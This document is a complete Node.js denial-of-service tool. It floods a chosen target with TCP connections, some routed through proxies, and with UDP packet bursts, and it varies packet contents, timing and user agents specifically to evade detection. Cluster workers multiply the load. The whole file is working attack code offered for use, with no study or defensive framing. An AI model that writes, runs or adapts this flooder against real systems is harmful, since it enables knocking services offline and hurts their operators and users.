#!/usr/bin/env node
const net = require('net');
const dgram = require('dgram');
const http = require('http');
const https = require('https');
const fs = require('fs');
const cluster = require('cluster');
const os = require('os');

const TARGET = process.argv[2];
const PORT = parseInt(process.argv[3]) || 80;
const DURATION = parseInt(process.argv[4]) || 60;
const PROXY_FILE = process.argv[5] || 'proxy.txt';

if (!TARGET) {
    console.log('Usage: node ack.js <target> <port> <duration> <proxy.txt>');
    process.exit(1);
}

class UltimateEvasion {
    constructor(workerId) {
        this.workerId = workerId;
        this.proxies = this.loadProxies();
        this.connections = new Map();
        this.attackIntervals = [];
        this.packetTemplates = this.generatePacketTemplates();
    }

    loadProxies() {
        try {
            if (!fs.existsSync(PROXY_FILE)) return [];
            const data = fs.readFileSync(PROXY_FILE, 'utf8');
            return data.split('\n')
                .map(line => line.trim())
                .filter(line => line && line.includes(':'))
                .slice(0, 500);
        } catch (error) {
            return [];
        }
    }

    generatePacketTemplates() {
        const templates = [];
        
        for (let i = 0; i < 100; i++) {
            templates.push(this.createUniquePacketTemplate(i));
        }
        
        return templates;
    }

    createUniquePacketTemplate(seed) {
        const size = 100 + (seed % 900);
        const buf = Buffer.alloc(size);
        
        const signature = (0x1234 + seed * 37) & 0xFFFF;
        buf.writeUInt16BE(signature, 0);
        
        buf.writeUInt8(seed % 256, 2);
        buf.writeUInt32BE(Date.now() % 0xFFFFFFFF, 3);
        
        for (let i = 7; i < size; i++) {
            buf.writeUInt8((i * seed + 13) % 256, i);
        }
        
        return buf;
    }

    async createRealisticConnection() {
        const techniques = [
            this.createStaggeredConnection.bind(this),
            this.createPersistentConnection.bind(this),
            this.createInteractiveConnection.bind(this)
        ];
        
        const technique = techniques[Math.floor(Math.random() * techniques.length)];
        return technique();
    }

    async createStaggeredConnection() {
        await this.delay(Math.random() * 5000 + 1000);
        return this.createBasicConnection();
    }

    async createPersistentConnection() {
        const connId = await this.createBasicConnection();
        if (connId) {
            const conn = this.connections.get(connId);
            if (conn) {
                setInterval(() => {
                    if (conn.socket.writable) {
                        conn.socket.write(this.getRandomPacket());
                    }
                }, Math.random() * 10000 + 5000);
            }
        }
        return connId;
    }

    async createInteractiveConnection() {
        const connId = await this.createBasicConnection();
        if (connId) {
            const conn = this.connections.get(connId);
            conn.socket.on('data', (data) => {
                setTimeout(() => {
                    if (conn.socket.writable) {
                        conn.socket.write(this.getRandomPacket());
                    }
                }, Math.random() * 1000 + 100);
            });
        }
        return connId;
    }

    async createBasicConnection() {
        if (this.proxies.length > 0 && Math.random() > 0.7) {
            return this.createProxyConnection();
        }
        return this.createDirectConnection();
    }

    async createProxyConnection() {
        const proxy = this.proxies[Math.floor(Math.random() * this.proxies.length)];
        const [host, port] = proxy.split(':');
        
        return new Promise((resolve) => {
            const req = http.request({
                hostname: host,
                port: parseInt(port),
                method: 'CONNECT',
                path: `${TARGET}:${PORT}`,
                headers: {
                    'Host': `${TARGET}:${PORT}`,
                    'User-Agent': this.getRandomUserAgent(),
                    'Proxy-Connection': 'Keep-Alive'
                },
                timeout: 15000
            });

            req.on('connect', (res, socket) => {
                const connId = Math.random().toString(36);
                this.connections.set(connId, { 
                    socket, 
                    type: 'PROXY',
                    lastActivity: Date.now()
                });
                this.startAdaptiveSending(socket);
                resolve(connId);
            });

            req.on('error', () => resolve(null));
            req.on('timeout', () => {
                req.destroy();
                resolve(null);
            });
            req.end();
        });
    }

    async createDirectConnection() {
        return new Promise((resolve) => {
            const socket = new net.Socket();
            const connId = Math.random().toString(36);

            socket.setTimeout(20000);
            socket.setNoDelay(true);
            socket.setKeepAlive(true, 45000);

            socket.connect(PORT, TARGET, () => {
                this.connections.set(connId, { 
                    socket, 
                    type: 'DIRECT',
                    lastActivity: Date.now()
                });
                this.startAdaptiveSending(socket);
                resolve(connId);
            });

            socket.on('error', () => {
                socket.destroy();
                resolve(null);
            });

            socket.on('timeout', () => {
                socket.destroy();
                this.connections.delete(connId);
            });

            socket.on('data', (data) => {
                const conn = this.connections.get(connId);
                if (conn) conn.lastActivity = Date.now();
            });
        });
    }

    startAdaptiveSending(socket) {
    let currentInterval = Math.floor(Math.random() * 28) + 1;
    let timeoutRef = null;
    let batchCount = 0;
    
    const executeBatch = () => {
        if (socket.writable && !socket.destroyed) {
            batchCount++;
            
            let packetsToSend;
            const rand = Math.random();
            
            if (rand < 0.15) {
                packetsToSend = Math.floor(Math.random() * 53) + 11;
            } else if (rand < 0.35) {
                packetsToSend = Math.floor(Math.random() * 115) + 62;
            } else if (rand < 0.6) {
                packetsToSend = Math.floor(Math.random() * 219) + 163;
            } else if (rand < 0.8) {
                packetsToSend = Math.floor(Math.random() * 314) + 361;
            } else if (rand < 0.95) {
                packetsToSend = Math.floor(Math.random() * 416) + 659;
            } else {
                packetsToSend = Math.floor(Math.random() * 213) + 978; 
            }
            
            const packets = [];
            for (let i = 0; i < packetsToSend; i++) {
                packets.push(this.getRandomPacket());
            }
            socket.write(Buffer.concat(packets));
            
            if (batchCount % 5 === 0) {
                currentInterval = Math.floor(Math.random() * 28) + 1;
            } else if (Math.random() < 0.35) {
                const change = Math.random() < 0.5 ? -3 : 3;
                currentInterval = Math.max(1, Math.min(28, currentInterval + change));
            }
            
            if (Math.random() < 0.15) {
                currentInterval = 1; // Very fast
            } else if (Math.random() < 0.13) {
                currentInterval = 28; // Very slow
            }
        }
        
        if (!socket.destroyed) {
            timeoutRef = setTimeout(executeBatch, currentInterval);
        }
    };
    
    timeoutRef = setTimeout(executeBatch, currentInterval);
    this.attackIntervals.push(() => clearTimeout(timeoutRef));
}

    getRandomPacket() {
        if (Math.random() > 0.7) {
            return this.packetTemplates[Math.floor(Math.random() * this.packetTemplates.length)];
        }
        
        return this.generatePolymorphicPacket();
    }

    generatePolymorphicPacket() {
        const types = [
            this.generateHandshakePacket.bind(this),
            this.generateDataPacket.bind(this),
            this.generateKeepAlivePacket.bind(this),
            this.generateHeartbeatPacket.bind(this)
        ];
        
        const generator = types[Math.floor(Math.random() * types.length)];
        return generator();
    }

    generateHandshakePacket() {
        const size = Math.floor(Math.random() * 500) + 100;
        const buf = Buffer.alloc(size);
        
        const magics = [0xFFFFFFFF, 0xDEADBEEF, 0xCAFEBABE, 0x12345678];
        buf.writeUInt32BE(magics[Math.floor(Math.random() * magics.length)], 0);
        
        buf.writeUInt16BE(Math.floor(Math.random() * 0xFFFF), 4);
        
        for (let i = 6; i < size; i++) {
            buf.writeUInt8(Math.floor(Math.random() * 256), i);
        }
        
        return buf;
    }

    generateDataPacket() {
        const size = Math.floor(Math.random() * 1000) + 500;
        const buf = Buffer.alloc(size);
        
        buf.writeUInt8(Math.floor(Math.random() * 0xFF), 0);
        
        buf.writeUInt32BE(Date.now() % 0xFFFFFFFF, 1);
        buf.writeUInt32BE(Math.floor(Math.random() * 1000000), 5);
        
        for (let i = 9; i < size; i++) {
            buf.writeUInt8((i * 13 + Math.floor(Math.random() * 256)) % 256, i);
        }
        
        return buf;
    }

    generateKeepAlivePacket() {
        const buf = Buffer.alloc(64 + Math.floor(Math.random() * 256));
        buf.writeUInt32BE(0x00000001, 0);
        buf.writeUInt32BE(Date.now() % 0xFFFFFFFF, 4);
        
        for (let i = 8; i < buf.length; i++) {
            buf.writeUInt8(Math.floor(Math.random() * 256), i);
        }
        
        return buf;
    }

    generateHeartbeatPacket() {
        const sizes = [1024, 2048, 3072, 4096, 8192];
        const size = sizes[Math.floor(Math.random() * sizes.length)];
        const buf = Buffer.alloc(size);
        
        buf.writeUInt8(0x02, 0);
        buf.writeUInt32BE(Date.now() % 0xFFFFFFFF, 1);
        buf.writeUInt16BE(Math.floor(Math.random() * 0xFFFF), 5);
        
        for (let i = 7; i < size; i++) {
            buf.writeUInt8(Math.floor(Math.random() * 256), i);
        }
        
        return buf;
    }

    getRandomUserAgent() {
        const agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'GameClient/1.0',
            'CustomGameEngine/2.1'
        ];
        return agents[Math.floor(Math.random() * agents.length)];
    }

    startConnectionManager() {
        const interval = setInterval(() => {
            const now = Date.now();
            
            for (const [id, conn] of this.connections) {
                if (conn.socket.destroyed || (now - conn.lastActivity > 60000)) {
                    conn.socket.destroy();
                    this.connections.delete(id);
                }
            }
            
            if (this.connections.size < 15) {
                this.createRealisticConnection();
            }
            
            if (Math.random() > 0.9 && this.connections.size > 5) {
                const ids = Array.from(this.connections.keys());
                const toRemove = ids.slice(0, Math.floor(ids.length * 0.2));
                toRemove.forEach(id => {
                    const conn = this.connections.get(id);
                    if (conn) conn.socket.destroy();
                });
            }
        }, 10000);

        this.attackIntervals.push(interval);
    }

    startAttack() {
        for (let i = 0; i < 8; i++) {
            setTimeout(() => {
                this.createRealisticConnection();
            }, i * 1500);
        }

        // Start Tcp
        this.startConnectionManager();

        // Start UDP
        this.startUDPFlood();
    }

    startUDPFlood() {
    this.udpSockets = [];
    this.udpIntervals = [];
    
    for (let i = 0; i < 5; i++) {
        const socket = dgram.createSocket('udp4');
        socket.unref();
        this.udpSockets.push(socket);
        
        let currentInterval = Math.random() * 5 + 4; // 4-9ms awal
        let intervalCount = 0;
        let intervalRef = null;
        
        const executeBurst = () => {
            const baseRanges = [
                {min: 274, max: 332},
                {min: 457, max: 587},  
                {min: 700, max: 759},
                {min: 873, max: 891},
                {min: 969, max: 987}
            ];
            
            const range = baseRanges[Math.floor(Math.random() * baseRanges.length)];
            let burstSize = Math.floor(Math.random() * (range.max - range.min + 1)) + range.min;
            
            if (intervalCount % 10 === 0) {
                burstSize = Math.floor(Math.random() * 500) + 300;
            } else if (intervalCount % 7 === 0) {
                burstSize = Math.floor(Math.random() * 300) + 200;
            }
            
            for (let i = 0; i < burstSize; i++) {
                const packet = this.generateUDPPacket();
                socket.send(packet, PORT, TARGET, () => {});
            }
            
            intervalCount++;
            
            if (intervalCount < 20) {
                if (Math.random() < 0.4) {
                    currentInterval = Math.random() * 6 + 3; // 3-9ms
                }
            } else if (intervalCount < 50) {  
                if (Math.random() < 0.25) {
                    currentInterval = Math.random() * 8 + 4; // 4-12ms
                }
            } else {
                if (Math.random() < 0.15) {
                    currentInterval = Math.random() * 7 + 9;
                }
            }
            
            if (Math.random() < 0.05) { // 5% chance
                currentInterval = Math.random() * 2 + 1; // Very fast 1-3ms
            }
            
            if (Math.random() < 0.03) { // 3% chance  
                currentInterval = Math.random() * 9 + 8 ;
            }
            
            intervalRef = setTimeout(executeBurst, currentInterval);
        };
        
        executeBurst();
        
        this.udpIntervals.push(() => clearTimeout(intervalRef));
    }
}

     generateUDPPacket() {
          const sizes = [8, 16, 32, 48, 64, 128]; // Multiple sizes
          const size = sizes[Math.floor(Math.random() * sizes.length)];
          const buf = Buffer.alloc(size);
    
          const signatures = [0xACAC, 0xBEEF, 0xCAFE, 0xDEAD, 0xFACE, 0xABCD, 0x1234];
          buf.writeUInt16BE(signatures[Math.floor(Math.random() * signatures.length)], 0);
    
          buf.writeUInt32BE((Date.now() + Math.floor(Math.random() * 1000)) % 0xFFFFFFFF, 2);
    
          for (let i = 6; i < size; i++) {
            buf.writeUInt8(Math.floor(Math.random() * 256), i);
         }
    
      return buf;
  }

    cleanup() {
    this.attackIntervals.forEach(cleanupFn => {
        if (typeof cleanupFn === 'function') cleanupFn();
        else clearInterval(cleanupFn);
    });
    
    if (this.udpIntervals) {
        this.udpIntervals.forEach(cleanupFn => cleanupFn());
    }
    
    this.connections.forEach(conn => conn.socket.destroy());
}

    delay(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    async start() {
        this.startAttack();
        
        setTimeout(() => {
            this.cleanup();
            process.exit(0);
        }, DURATION * 1000);
    }
}

if (cluster.isPrimary) {
    const workers = Math.min(os.cpus().length, 2);
    
    for (let i = 0; i < workers; i++) {
        cluster.fork({ WORKER_ID: i });
    }

    setTimeout(() => {
        process.exit(0);
    }, DURATION * 1000 + 5000);

} else {
    const workerId = process.env.WORKER_ID;
    const attack = new UltimateEvasion(workerId);
    attack.start();
}